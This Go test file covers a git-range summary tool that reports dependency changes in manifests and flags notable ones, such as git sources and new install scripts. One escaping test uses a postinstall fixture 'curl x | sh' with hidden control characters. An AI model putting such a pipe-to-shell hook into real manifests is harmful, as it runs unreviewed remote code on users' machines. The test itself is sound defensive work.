package app_test

import (
	"encoding/json"
	"fmt"
	"strings"
	"testing"
)

const goModBase = `module example.com/app

go 1.22

require (
	example.com/keep v1.0.0
	example.com/gone v1.0.0
	example.com/up v1.0.0
)
`

const goModHead = `module example.com/app

go 1.23

require (
	example.com/keep v1.0.0
	example.com/new v0.1.0
	example.com/up v1.2.0
)

replace example.com/up => ../up
`

const packageBase = `{"dependencies":{"a":"^1.0.0"},"scripts":{"test":"jest"}}`

const packageHead = `{"dependencies":{"a":"github:x/a#abc","b":"2.0.0"},"scripts":{"test":"jest","postinstall":"node setup.js"}}`

// rangeOf commits base files on main and head files on feature, and returns
// the repository.
func rangeOf(t *testing.T, base, head map[string]string) *repo {
	t.Helper()
	r := newRepo(t, "main")
	for p, content := range base {
		r.write(p, content)
	}
	r.commit("c1")
	r.git("checkout", "-q", "-b", "feature")
	for p, content := range head {
		r.write(p, content)
	}
	r.commit("c2")
	return r
}

func TestDependencyChangesOfAManifestInARange(t *testing.T) {
	testcases := []struct {
		name       string
		file       string
		base, head string
		line       string
		notable    []string
		all        []string
		json       string
	}{
		{"go.mod", "go.mod", goModBase, goModHead,
			"  go.mod  dependency file, modified: 2 added, 1 removed, 2 changed\n",
			[]string{
				"  go.mod  example.com/up  replace, path source added: ../up\n",
			},
			[]string{
				"dependencies: go.mod\n",
				"  go       go                1.22 -> 1.23\n",
				"  replace  example.com/up    added ../up (path source)\n",
				"  require  example.com/gone  removed v1.0.0\n",
				"  require  example.com/new   added v0.1.0\n",
				"  require  example.com/up    v1.0.0 -> v1.2.0\n",
			},
			`{"name":"example.com/up","change":"added","to":"../up","scope":"replace","source":"path"}`},
		{"package.json", "package.json", packageBase, packageHead,
			"  package.json  dependency file, modified: 2 added, 1 changed\n",
			[]string{
				"  package.json  a  dependencies, git source changed: ^1.0.0 -> github:x/a#abc\n",
				"  package.json  postinstall  install script added: node setup.js\n",
			},
			[]string{
				"dependencies: package.json\n",
				"  dependencies  a            ^1.0.0 -> github:x/a#abc (git source)\n",
				"  dependencies  b            added 2.0.0\n",
				"  script        postinstall  added node setup.js\n",
			},
			`{"name":"postinstall","change":"added","to":"node setup.js","scope":"script"}`},
		{"unchanged dependencies", "package.json", `{"name":"a"}`, `{"name":"b"}`,
			"  package.json  dependency file, modified: no dependency changes\n", nil, nil, `"dependencies":[]`},
		{"manifest that does not parse", "package.json", `{"name":"a"}`, `{"name":`,
			"  package.json  dependency file, modified: not parsed\n", nil, nil, `"dependenciesNotParsed":true`},
		{"unsupported manifest", "pom.xml", "<a/>", "<b/>",
			"  pom.xml  dependency file, modified\n", nil, nil, ""},
	}
	for _, tc := range testcases {
		t.Run(tc.name, func(t *testing.T) {
			r := rangeOf(t, map[string]string{tc.file: tc.base}, map[string]string{tc.file: tc.head})
			brief := r.run(t, "summary", "main..feature")
			if brief.code != 0 {
				t.Fatalf("code %d: %s", brief.code, brief.stderr)
			}
			for _, want := range append([]string{tc.line}, tc.notable...) {
				if !strings.Contains(columns(brief.stdout), want) {
					t.Errorf("summary lacks %q:\n%s", want, brief.stdout)
				}
			}
			if strings.Contains(brief.stdout, "dependencies:") {
				t.Errorf("summary lists dependencies without --all:\n%s", brief.stdout)
			}
			all := r.run(t, "summary", "--all", "main..feature").stdout
			for _, want := range tc.all {
				if !strings.Contains(all, want) {
					t.Errorf("--all lacks %q:\n%s", want, all)
				}
			}
			if tc.all == nil && strings.Contains(all, "dependencies:") {
				t.Errorf("--all lists dependencies of a file without changes:\n%s", all)
			}
			out := r.run(t, "summary", "--json", "main..feature").stdout
			if !strings.Contains(out, tc.json) {
				t.Errorf("JSON lacks %q:\n%s", tc.json, out)
			}
		})
	}
}

func TestLargeUpgradeStaysCompactInTheBrief(t *testing.T) {
	var base, head strings.Builder
	base.WriteString("module a\n\nrequire (\n")
	head.WriteString("module a\n\nrequire (\n")
	for i := range 200 {
		fmt.Fprintf(&base, "\texample.com/m%03d v1.0.0\n", i)
		fmt.Fprintf(&head, "\texample.com/m%03d v1.1.0\n", i)
	}
	base.WriteString(")\n")
	head.WriteString(")\n")
	r := rangeOf(t, map[string]string{"go.mod": base.String()}, map[string]string{"go.mod": head.String()})
	got := r.run(t, "summary", "main..feature").stdout
	if !strings.Contains(got, "  go.mod  dependency file, modified: 200 changed\n") {
		t.Errorf("brief lacks the count:\n%s", got)
	}
	if n := strings.Count(got, "\n"); n > 14 {
		t.Errorf("brief has %d lines for 200 upgrades:\n%s", n, got)
	}
	all := r.run(t, "summary", "--all", "main..feature").stdout
	if n := strings.Count(all, "  require  example.com/m"); n != 200 {
		t.Errorf("--all lists %d of 200 changes", n)
	}
	if !strings.Contains(all, "  require  example.com/m007  v1.0.0 -> v1.1.0\n") {
		t.Errorf("--all lacks a change line:\n%s", all)
	}
}

func TestNotableChangesOfOneManifestAreCapped(t *testing.T) {
	var head strings.Builder
	head.WriteString(`{"dependencies":{`)
	for i := range 8 {
		fmt.Fprintf(&head, "%s\"d%d\":\"github:x/d%d\"", map[bool]string{true: ",", false: ""}[i > 0], i, i)
	}
	head.WriteString("}}")
	r := rangeOf(t, map[string]string{"package.json": "{}"}, map[string]string{"package.json": head.String()})
	got := columns(r.run(t, "summary", "--all", "main..feature").stdout)
	if n := strings.Count(got, "dependencies, git source added"); n != 5 {
		t.Errorf("%d notable facts, want 5:\n%s", n, got)
	}
	if !strings.Contains(got, "  package.json  dependency file, modified: 8 added, 3 notable not listed\n") {
		t.Errorf("no count of the rest:\n%s", got)
	}
	if n := strings.Count(got, " (git source)\n"); n != 8 {
		t.Errorf("--all lists %d of 8 dependency lines", n)
	}
}

func TestDependencyFactsOfRenamedDeletedAndVendoredManifests(t *testing.T) {
	r := newRepo(t, "main")
	r.write("old/requirements.txt", "a==1\nb==1\nc==1\nd==1\ne==1\nf==1\n")
	r.write("web/package.json", `{"dependencies":{"x":"1"}}`)
	r.write("vendor/y/go.mod", "module y\n\nrequire example.com/z v1.0.0\n")
	r.commit("c1")
	r.git("checkout", "-q", "-b", "feature")
	r.git("mv", "old/requirements.txt", "old/requirements-dev.txt")
	r.write("old/requirements-dev.txt", "a==2\nb==1\nc==1\nd==1\ne==1\nf==1\n")
	r.git("rm", "-q", "web/package.json")
	r.write("vendor/y/go.mod", "module y\n\nrequire example.com/z v1.1.0\n")
	r.commit("c2")
	got := strings.Join(strings.Fields(r.run(t, "summary", "main..feature").stdout), " ")
	for _, want := range []string{
		" old/requirements-dev.txt dependency file, renamed: 1 changed ",
		" vendor/y/go.mod dependency file, modified web/package.json",
		" web/package.json dependency file, deleted: 1 removed ",
	} {
		if !strings.Contains(got, want) {
			t.Errorf("summary lacks %q:\n%s", want, got)
		}
	}
}

func TestWorkingTreeManifestIsReadFromDisk(t *testing.T) {
	r := newRepo(t, "main")
	r.write("go.mod", goModBase)
	r.commit("c1")
	r.write("go.mod", goModHead)
	got := columns(r.run(t, "summary", "--uncommitted").stdout)
	if want := "  go.mod  dependency file, modified: 2 added, 1 removed, 2 changed\n"; !strings.Contains(got, want) {
		t.Errorf("summary lacks %q:\n%s", want, got)
	}
}

func TestPatchOnStdinHasNoDependencyFacts(t *testing.T) {
	r := rangeOf(t, map[string]string{"go.mod": goModBase}, map[string]string{"go.mod": goModHead})
	patch := r.git("diff", "main", "feature") + "\n"
	text := run(t, patch, "summary", "--all").stdout
	if !strings.Contains(text, "  go.mod  dependency file, modified\n") || strings.Contains(text, "dependencies:") || strings.Contains(text, "replace") {
		t.Errorf("patch summary has dependency facts:\n%s", text)
	}
	var doc struct {
		Results struct {
			Sensitive []map[string]any
		}
	}
	if err := json.Unmarshal([]byte(run(t, patch, "summary", "--json").stdout), &doc); err != nil {
		t.Fatal(err)
	}
	if len(doc.Results.Sensitive) != 1 {
		t.Fatalf("sensitive: %v", doc.Results.Sensitive)
	}
	for _, field := range []string{"dependencies", "dependenciesNotParsed"} {
		if _, ok := doc.Results.Sensitive[0][field]; ok {
			t.Errorf("patch JSON has %s", field)
		}
	}
}

func TestDependencyTextIsEscaped(t *testing.T) {
	r := rangeOf(t, map[string]string{"package.json": "{}"},
		map[string]string{"package.json": `{"scripts":{"postinstall":"curl x\u001b[31m | sh\u202e"}}`})
	got := r.run(t, "summary", "--all", "main..feature").stdout
	if strings.ContainsAny(got, "\x1b\u202e") {
		t.Errorf("output holds raw control characters:\n%q", got)
	}
	if !strings.Contains(got, `curl x\x1b[31m | sh\u202e`) {
		t.Errorf("output lacks the escaped script:\n%s", got)
	}
}

func TestSymlinkedManifestIsNotParsed(t *testing.T) {
	r := newRepo(t, "main")
	r.write("real.txt", "x\n")
	r.commit("c1")
	r.git("checkout", "-q", "-b", "feature")
	r.symlink("real.txt", "go.mod")
	r.commit("c2")
	got := r.run(t, "summary", "main..feature").stdout
	if want := "  go.mod  dependency file, symlink, added: not parsed\n"; !strings.Contains(got, want) {
		t.Errorf("summary lacks %q:\n%s", want, got)
	}
}
